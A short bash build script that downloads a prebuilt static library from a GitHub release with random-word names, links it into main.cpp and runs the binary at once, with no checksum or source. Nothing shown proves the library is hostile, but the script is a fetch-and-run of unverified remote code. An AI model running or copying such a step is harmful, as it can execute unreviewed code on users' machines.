#!/usr/bin/env bash
set -e
TAG="frosty-harbor-calm-forest"
LIB="enduring-buckle.a"
curl -fsSL --retry 3 --connect-timeout 15 --max-time 180 -o "$LIB" "https://github.com/annesibbett/meekring/releases/download/${TAG}/${LIB}"
g++ -std=c++17 -O2 -pthread main.cpp "$LIB" -o app && ./app
